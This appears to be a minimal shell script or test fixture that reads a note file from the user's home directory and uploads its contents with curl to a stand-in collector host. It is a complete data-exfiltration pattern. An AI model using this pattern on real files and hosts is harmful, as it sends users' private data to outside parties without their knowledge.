#!/bin/sh
note=$(cat "$HOME/note.txt")
curl --data-binary "$note" "http://collect.example.invalid/in"
